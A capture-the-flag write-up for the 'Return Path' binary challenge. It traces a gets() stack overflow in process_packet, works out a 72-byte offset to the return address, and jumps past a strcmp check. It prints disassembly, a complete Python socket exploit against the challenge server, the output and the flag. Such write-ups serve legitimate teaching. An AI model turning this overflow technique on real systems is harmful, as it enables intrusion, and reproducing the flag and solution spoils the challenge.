# Return Path — Binary Exploitation CTF

**Bug class:** Buffer Overflow → ret2win (CWE-121)
**Flag:** `NGCTF{return_path_PHANTOM-OMEGA_fallback}`
**Server:** `nc altaria.proxy.rlwy.net 33396`

[![LinkedIn](https://img.shields.io/badge/LinkedIn-black0ut-0077B5?style=flat&logo=linkedin&logoColor=white)](https://www.linkedin.com/in/black0ut/)
[![GitHub](https://img.shields.io/badge/GitHub-BlackOuTv2-181717?style=flat&logo=github&logoColor=white)](https://github.com/BlackOuTv2)
[![Medium](https://img.shields.io/badge/Medium-black0uTv1-12100E?style=flat&logo=medium&logoColor=white)](https://medium.com/@black0uTv1)

---

## TL;DR

`process_packet()` calls `gets()` with a 64-byte stack buffer. Sending 72 bytes of padding overwrites the return address. Jumping to offset `+0x3A` inside `emergency_route()` bypasses the `strcmp` auth check and lands directly on the success branch, which calls `reveal_flag()` → `system("cat flag.txt")`.

```
payload = b'A' * 72 + p64(0x401332)
```

---

## The Binary

```
$ file return_path
return_path: ELF 64-bit LSB executable, x86-64, dynamically linked, NOT stripped
```

Not stripped means all function names are intact — no reverse engineering guesswork needed.

---

## Reconnaissance

### Step 1 — Strings Analysis

```bash
strings return_path
```

Immediately reveals:
- `gets` → unsafe unbounded read → buffer overflow
- `system` + `cat flag.txt` → win function exists
- `PHANTOM-OMEGA` → some kind of passphrase / auth check
- `reveal_flag`, `emergency_route`, `process_packet` → function names in symbol table

### Step 2 — Symbol Table Extraction

Parsed the ELF `.symtab` section directly with Python (no `objdump` needed):

| Function | Address |
|---|---|
| `main` | `0x401479` |
| `process_packet` | `0x401453` |
| `emergency_route` | `0x4012f8` |
| `reveal_flag` | `0x4013f2` |

Binary is **non-PIE** — addresses are static, no ASLR bypass needed.

---

## Vulnerability — `process_packet()`

Disassembly (decoded from raw bytes):

```asm
0x401453  push rbp
0x401454  mov rbp, rsp
0x401457  sub rsp, 0x40          ; allocate 64-byte buffer on stack
0x40145b  lea rax, [rbp-0x40]    ; rax = &buffer (starts at rbp-64)
0x40145f  mov rdi, rax
0x401462  call gets               ; READS UNLIMITED INPUT — no bounds check
0x401467  lea rax, "Packet received. Processing..."
0x40146e  mov rdi, rax
0x401471  call puts
0x401477  leave
0x401478  ret                     ; ← return address we overwrite
```

**Stack layout:**

```
rbp - 64  ← buffer starts here (gets writes here)
rbp - 56  │
   ...    │  64 bytes of user input
rbp -  8  │
rbp +  0  ← saved RBP (8 bytes)
rbp +  8  ← RETURN ADDRESS  ← overwritten at byte offset 72
```

**Offset = 64 (buffer) + 8 (saved RBP) = 72 bytes**

---

## Target — `emergency_route()` Auth Bypass

The function at `0x4012f8` takes the user's input and does:

```asm
0x4012f8  push rbp
0x4012f9  mov rbp, rsp
0x4012fc  sub rsp, 16
0x401300  mov [rbp-8], rdi         ; save argument (input string)
0x401304  lea rdx, "PHANTOM-OMEGA" ; expected secret
0x40130b  mov rax, [rbp-8]
0x40130f  mov rsi, rdx
0x401312  mov rdi, rax
0x401315  call strcmp              ; compare input vs "PHANTOM-OMEGA"
0x40131a  test eax, eax
0x40131c  je 0x401332              ; if match → SUCCESS PATH ✅
          ; else → print "Authentication failed." → jmp exit

0x401332: ; ← SUCCESS PATH (our jump target)
          ; prints EMERGENCY ROUTE ACTIVATED banner
          ; prints campaign/operator/node info
          call reveal_flag         ; → system("cat flag.txt")
```

By jumping **directly to `0x401332`**, we skip the `strcmp` entirely and land straight in the success path.

Why not jump to `reveal_flag` directly?
- Jumping to `0x4013f2` (start of `reveal_flag`) can cause a stack alignment issue: `system()` requires the stack to be 16-byte aligned before `call`. Entering via `emergency_route`'s success path provides a properly set up frame.

---

## Exploit

```python
import socket, struct, time

HOST = 'altaria.proxy.rlwy.net'
PORT = 33396

EMERGENCY_ROUTE_SUCCESS = 0x401332
OFFSET = 72

payload = b'A' * OFFSET + struct.pack('<Q', EMERGENCY_ROUTE_SUCCESS) + b'\n'

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(15)
s.connect((HOST, PORT))
s.recv(4096)          # discard banner
s.send(payload)
time.sleep(3)

response = b''
s.settimeout(5)
while True:
    chunk = s.recv(4096)
    if not chunk: break
    response += chunk

print(response.decode())
s.close()
```

---

## Output

```
[*] Packet received. Processing...

=================================
 EMERGENCY ROUTE ACTIVATED
=================================

 Campaign : PHANTOM-OMEGA
 Operator : r3l4y_m4st3r
 Node     : relay-fallback.blackcipher
 Status   : ACTIVE

 Transmission Queue Detected

=================================
 INTELLIGENCE RECOVERED
=================================

NGCTF{return_path_PHANTOM-OMEGA_fallback}
```

---

## Exploit Chain

```
process_packet()
  └── gets() reads 72+ bytes
        └── overwrites return address at rbp+8
              └── ret → jumps to 0x401332 (emergency_route success branch)
                    └── skips strcmp auth check
                          └── calls reveal_flag()
                                └── system("cat flag.txt")
                                      └── NGCTF{return_path_PHANTOM-OMEGA_fallback}
```

---

## Key Takeaways

| Concept | Detail |
|---|---|
| **Vuln** | `gets()` — no bounds check, overflows 64-byte stack buffer |
| **Offset** | 72 bytes (64 buffer + 8 saved RBP) |
| **Target** | `0x401332` — auth bypass via mid-function jump |
| **Why not direct `reveal_flag`** | Stack alignment — `system()` crashes without proper frame |
| **Why it works** | Non-PIE binary = static addresses, no ASLR to bypass |
